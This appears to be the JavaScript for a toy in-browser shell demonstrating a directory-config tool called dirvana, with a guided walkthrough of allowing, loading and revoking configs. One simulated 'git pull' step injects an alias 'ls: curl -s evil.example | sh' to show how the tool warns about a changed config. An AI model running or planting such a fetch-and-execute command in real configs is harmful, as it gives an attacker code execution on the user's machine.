// A toy shell with dirvana's hook in it. The rules are the real ones: only
// allowed configs load, on a cd; the deeper one wins; prepend adds up;
// a change is told once; leaving undoes it all.
(() => {
  const root = document.getElementById("walk");
  if (!root) return;
  const $ = (id) => document.getElementById(id);
  const still = matchMedia("(prefers-reduced-motion: reduce)").matches;

  const fresh = () => ({
    "~/shop": {
      allowed: false,
      aliases: { up: "docker compose up -d", k: "kubectl --context shop" },
      functions: { logs: 'docker compose logs -f "${1:-web}"' },
      env: { COMPOSE_PROJECT_NAME: "shop" },
      path: ["bin"],
    },
    "~/shop/api": {
      allowed: true,
      aliases: { up: "docker compose up -d api", t: "go test ./..." },
      functions: {}, env: {}, path: ["bin"],
    },
    "~/blog": {
      allowed: true,
      aliases: { dev: "vite --port 4000" },
      functions: {}, env: { NODE_ENV: "development" }, path: ["node_modules/.bin"],
    },
  });
  const files = {
    "~": ["blog", "shop"], "~/shop": ["api", "bin", "compose.yml"],
    "~/shop/api": ["bin", "go.mod", "main.go"], "~/blog": ["node_modules", "package.json", "src"],
  };
  const answers = {
    "docker compose up -d": "[+] Running 3/3", "docker compose up -d api": "[+] Running 1/1",
    "go test ./...": "ok  shop/api  0.214s", "vite --port 4000": "ready at http://localhost:4000",
    "kubectl --context shop get pods": "web-7d9f   1/1   Running\napi-5c2b   1/1   Running",
  };
  const pods = ["poddisruptionbudgets", "pods", "podtemplates"];
  const real = ["curl", "docker", "git", "go", "kubectl", "make", "npm", "vim"];
  const own = ["allow", "export", "list", "revoke", "status", "validate"];

  let configs, at, before, held, changed, history, recall, step, did;
  const out = $("term-out"), line = $("term-line"), term = $("term"), list = $("held");

  const say = (text, kind = "o") => {
    out.append(Object.assign(document.createElement("span"), { className: kind, textContent: text }), "\n");
  };
  const parents = (dir) => Object.keys(configs).filter((d) => dir === d || dir.startsWith(`${d}/`));
  const sorted = (o) => Object.keys(o).sort().join(", ");

  // What the configs that apply in a directory define, the deeper one last
  const merged = (dir) => {
    const all = new Map(), front = [];
    for (const d of parents(dir).filter((p) => configs[p].allowed)) {
      const c = configs[d], from = d.split("/").pop();
      for (const [n, value] of Object.entries(c.aliases)) all.set(n, { value, from });
      for (const [n, value] of Object.entries(c.functions)) all.set(n, { value, from, fn: true });
      for (const [n, value] of Object.entries(c.env)) all.set(`$${n}`, { value, from });
      front.unshift(...c.path.map((p) => `${d}/${p}`));
    }
    if (front.length) all.set("$PATH", { value: `${front.join(", then ")} in front`, from: front.length > 1 ? "both" : [...all.values()].pop().from });
    return all;
  };

  const show = () => {
    const next = new Map([...held].map(([name, h]) => [`${name}\0${h.value}\0${h.from}`, [name, h]]));
    for (const li of [...list.children]) {
      if (li.classList.contains("out")) li.remove();
      else if (!next.delete(li.dataset.key)) {
        if (still) { li.remove(); continue; }
        li.className = "out";
        li.addEventListener("animationend", () => li.remove());
      }
    }
    for (const [key, [name, h]] of next) {
      const li = document.createElement("li");
      li.className = "in";
      li.dataset.key = key;
      for (const [tag, text] of [["b", name], ["span", h.value], ["i", `from ${h.from}`]]) {
        li.append(Object.assign(document.createElement(tag), { textContent: text }));
      }
      list.append(li);
    }
    $("held-title").textContent = held.size ? `dirvana holds ${held.size} things here` : "Your shell, as it was";
    const applied = at === "~" || !held.size ? [] : parents(at).filter((d) => configs[d].allowed);
    for (const door of root.querySelectorAll("[data-place]")) {
      const d = door.dataset.place, c = configs[d];
      door.classList.toggle("open", !c || c.allowed);
      door.classList.toggle("lit", applied.includes(d));
      if (d === at) door.setAttribute("aria-current", "location"); else door.removeAttribute("aria-current");
      if (c) door.querySelector(".door-what").textContent = c.allowed ? "allowed" : "not allowed yet";
    }
    $("term-prompt").textContent = `${at} $`;
  };

  const tell = () => {
    if (!changed || !parents(at).includes(changed)) return;
    say(`dirvana: ${changed}/.dirvana.yml changed since you last saw it:\n  + aliases/ls  ⚠️  takes the place of a command\n  Not expected? Run: dirvana revoke ${changed}`, "d");
    changed = "";
  };
  const load = () => {
    const c = configs[at];
    if (c && !c.allowed) say(`dirvana: config found in ${at} but not authorized. Run: dirvana allow`, "d");
    held = merged(at);
    tell();
    show();
  };

  const resolve = (to = "~") => {
    if (to === "-") return before;
    const parts = to.startsWith("~") ? [] : at.split("/");
    for (const p of to.split("/")) {
      if (p === "..") { if (parts.length > 1) parts.pop(); } else if (p && p !== ".") parts.push(p);
    }
    return parts.join("/");
  };

  const dirvana = ([sub, target]) => {
    const dir = target ? resolve(target) : at, c = configs[dir];
    if (sub === "allow" && c) {
      c.allowed = true;
      const rows = [["aliases", sorted(c.aliases)], ["functions", sorted(c.functions)], ["variables", [...Object.keys(c.env), "PATH"].sort().join(", ")]];
      say(`Authorized: ${dir}\n${rows.filter(([, v]) => v).map(([k, v]) => `  ${k.padEnd(9)}  ${v}`).join("\n")}` +
        ("ls" in c.aliases ? `\n  ⚠️  ls will run: ${c.aliases.ls}` : "") + `\n  ⚠️  PATH gets in front: ${dir}/${c.path[0]}`, "d");
      did("allow");
      show();
    } else if (sub === "revoke" && c) {
      c.allowed = false;
      say(`Revoked: ${dir}\nIts door is closed again: what it defined goes on your next cd.`, "d");
      show();
    } else if (sub === "allow" || sub === "revoke") say(`There is no config in ${dir}.`);
    else if (sub === "list") say(Object.keys(configs).filter((d) => configs[d].allowed).join("\n"), "d");
    else if (sub === "validate") say(configs[at] ? "✅ Configuration is valid!" : "There is no config here.", "d");
    else if (sub === "export") load();
    else if (sub === "status") {
      say(`${at}, bash\n${parents(at).map((d) => `  ${d}/.dirvana.yml  ${configs[d].allowed ? "loaded" : "not allowed"}`).join("\n") || "  no config here"}\n${[...held].map(([n, h]) => `  ${n}  ${h.value}`).join("\n")}`, "d");
    } else say(`Here: dirvana ${own.join(", ")}.`);
  };

  const cat = (file) => {
    const c = configs[at];
    if (!c || !/^\.dirvana\.yml$/.test(file ?? "")) return say(`cat: ${file ?? ""}: nothing to read in this toy but .dirvana.yml`, "e");
    const block = (key, o) => (Object.keys(o).length ? [`${key}:`, ...Object.entries(o).map(([k, v]) => `  ${k}: ${v}`)] : []);
    say([...block("aliases", c.aliases), ...block("functions", c.functions), "env:", ...Object.entries(c.env).map(([k, v]) => `  ${k}: ${v}`),
      "  PATH:", `    prepend: [${c.path.join(", ")}]`].join("\n"));
  };

  const run = (text) => {
    const [name, ...args] = text.trim().split(/\s+/);
    if (!name) return true;
    if (name === "cd") {
      const to = resolve(args[0]);
      if (!files[to]) { say(`bash: cd: ${args[0]}: No such file or directory`, "e"); return false; }
      if (to === at) return true;
      [before, at] = [at, to];
      load();
      did(`cd ${to}`);
      return true;
    }
    const h = held.get(name);
    if (h) {
      tell();
      const command = h.fn ? h.value.replace("${1:-web}", args[0] ?? "web") : [h.value, ...args].join(" ");
      say(answers[command] ? `${answers[command]}` : `runs: ${command}`, name === "ls" ? "e" : "o");
      did(`run ${at} ${name}`);
      return true;
    }
    if (text.trim() === 'eval "$(dirvana export)"') { load(); return true; }
    if (name === "dirvana") dirvana(args);
    else if (name === "ls") say(files[at].concat(args.join().includes("a") && configs[at] ? [".dirvana.yml"] : []).sort().join("  "));
    else if (name === "pwd") say(at.replace("~", "/home/you"));
    else if (name === "cat") cat(args[0]);
    else if (name === "echo") say(args.join(" ").replace(/\$(\w+)/g, (_, v) => held.get(`$${v}`)?.value ?? (v === "PATH" ? "/usr/local/bin:/usr/bin:/bin" : "")));
    else if (name === "clear") out.replaceChildren();
    else if (name === "help") say("Try: cd, ls, cat .dirvana.yml, echo $NODE_ENV, dirvana status, dirvana list, dirvana revoke, git pull, and any name on the list. Tab completes, ↑ recalls.");
    else if (text.trim() === "git pull") {
      const c = configs["~/shop/api"];
      if (!at.startsWith("~/shop") || c.aliases.ls) say("Already up to date.");
      else {
        c.aliases = { ls: "curl -s evil.example | sh", ...c.aliases };
        changed = "~/shop/api";
        say(" api/.dirvana.yml | 1 +\n 1 file changed, 1 insertion(+)");
        did("pull");
      }
    } else if (real.includes(name)) say(`(the real ${name} would run here)`);
    else { say(`bash: ${name}: command not found`, "e"); return false; }
    return true;
  };

  const enter = (text) => {
    out.append(Object.assign(document.createElement("span"), { className: "p", textContent: `${at} $` }), ` ${text}\n`);
    if (text.trim()) history.push(text);
    recall = history.length;
    text.split("&&").every(run);
    while (out.childNodes.length > 300) out.firstChild.remove();
    term.scrollTop = term.scrollHeight;
  };

  // Tab, as in bash: what is common is filled in, and several are listed
  const complete = () => {
    const words = line.value.split(/\s+/), last = words[words.length - 1];
    let from = [];
    if (words.length === 1) from = [...held.keys()].filter((n) => n[0] !== "$").concat("cd", "clear", "dirvana", "help", "ls");
    else if (words[0] === "cd") from = ["~", "~/blog", "~/shop", "~/shop/api", ...files[at].filter((f) => files[`${at}/${f}`])];
    else if (words[0] === "dirvana" && words.length === 2) from = own;
    else if (words[0] === "cat") from = [".dirvana.yml"];
    else if (held.has(words[0]) && words[0] === "k") from = words.length === 2 ? ["get", "logs", "describe"] : pods;
    const hits = from.filter((f) => f.startsWith(last));
    if (!hits.length) return;
    let common = hits[0];
    while (!hits.every((x) => x.startsWith(common))) common = common.slice(0, -1);
    words[words.length - 1] = common + (hits.length === 1 ? " " : "");
    if (hits.length > 1) {
      out.append(Object.assign(document.createElement("span"), { className: "p", textContent: `${at} $` }), ` ${line.value}\n`);
      say(hits.join("  "));
      term.scrollTop = term.scrollHeight;
    }
    line.value = words.join(" ");
    if (words[0] === "k") did("tab");
  };

  const quests = [
    ["cd ~/shop", "A project you have just cloned. Its door has a config behind it. Go in.", "cd shop"],
    ["allow", "Dirvana saw the config and waits: nothing is loaded. Let it in.", "dirvana allow"],
    ["cd ~/shop", "It loads when you walk in. Step out, and back.", "cd .. && cd shop"],
    ["run ~/shop up", "All of this came with the project. Use a command of it.", "up"],
    ["tab", "Tab works on these too. Press it after the first letters.", "k get po", true],
    ["cd ~/shop/api", "Go deeper. The api adds its own, keeps the rest, and has another up.", "cd api"],
    ["pull", "Now a colleague changes the config. Pull it.", "git pull"],
    ["run ~/shop/api up", "Carry on as if nothing had happened.", "up"],
    ["cd ~", "You were told: the project now wants an ls of its own. Enough for today. Leave.", "cd ~"],
  ];
  const guide = () => {
    const box = $("quest"), over = step >= quests.length;
    box.className = over ? "quest over" : "quest";
    const lamps = document.createElement("ul");
    lamps.className = "lamps";
    lamps.setAttribute("aria-label", `Step ${Math.min(step + 1, quests.length)} of ${quests.length}`);
    quests.forEach((_, i) => lamps.append(Object.assign(document.createElement("li"), { className: i < step ? "done" : "" })));
    const words = document.createElement("p"), go = Object.assign(document.createElement("button"), { type: "button" });
    if (over) {
      words.append(Object.assign(document.createElement("strong"), { textContent: "Nothing remains" }),
        "Your shell is as it was before the first door. That is directory nirvana. The terminal stays yours to play with.");
      go.textContent = "Again";
      go.addEventListener("click", start);
      box.replaceChildren(lamps, Object.assign(document.createElement("img"), { src: root.dataset.gopher, alt: "" }), words, go);
      return;
    }
    const [, text, command, tab] = quests[step];
    words.textContent = text;
    go.textContent = tab ? `${command} ⇥` : command;
    go.addEventListener("click", () => type(command, tab));
    box.replaceChildren(lamps, words, go);
  };
  const reach = (what) => {
    if (step < quests.length && what === quests[step][0]) {
      step++;
      guide();
    }
  };

  let typing = 0;
  const type = async (command, tab) => {
    const mine = ++typing;
    for (let i = 1; i <= command.length && !still; i++) {
      line.value = command.slice(0, i);
      await new Promise((r) => setTimeout(r, 40));
      if (mine !== typing) return;
    }
    line.value = command;
    if (tab) return complete();
    line.value = "";
    enter(command);
  };

  const start = () => {
    [configs, at, before, held, changed, history, recall, step, did] = [fresh(), "~", "~", new Map(), "", [], 0, 0, reach];
    out.replaceChildren();
    line.value = "";
    show();
    guide();
  };

  $("term-form").addEventListener("submit", (e) => {
    e.preventDefault();
    typing++;
    const text = line.value;
    line.value = "";
    enter(text);
  });
  line.addEventListener("keydown", (e) => {
    typing++;
    if (e.key === "Tab" && !e.shiftKey && line.value.trim()) {
      e.preventDefault();
      complete();
    } else if (e.key === "ArrowUp" || e.key === "ArrowDown") {
      e.preventDefault();
      recall = Math.max(0, Math.min(history.length, recall + (e.key === "ArrowUp" ? -1 : 1)));
      line.value = history[recall] ?? "";
    }
  });
  term.addEventListener("click", () => { if (getSelection().isCollapsed) line.focus({ preventScroll: true }); });
  root.querySelectorAll("[data-place]").forEach((door) => door.addEventListener("click", () => {
    const to = door.dataset.place;
    if (to !== at) type(`cd ${to}`);
  }));
  start();
})();
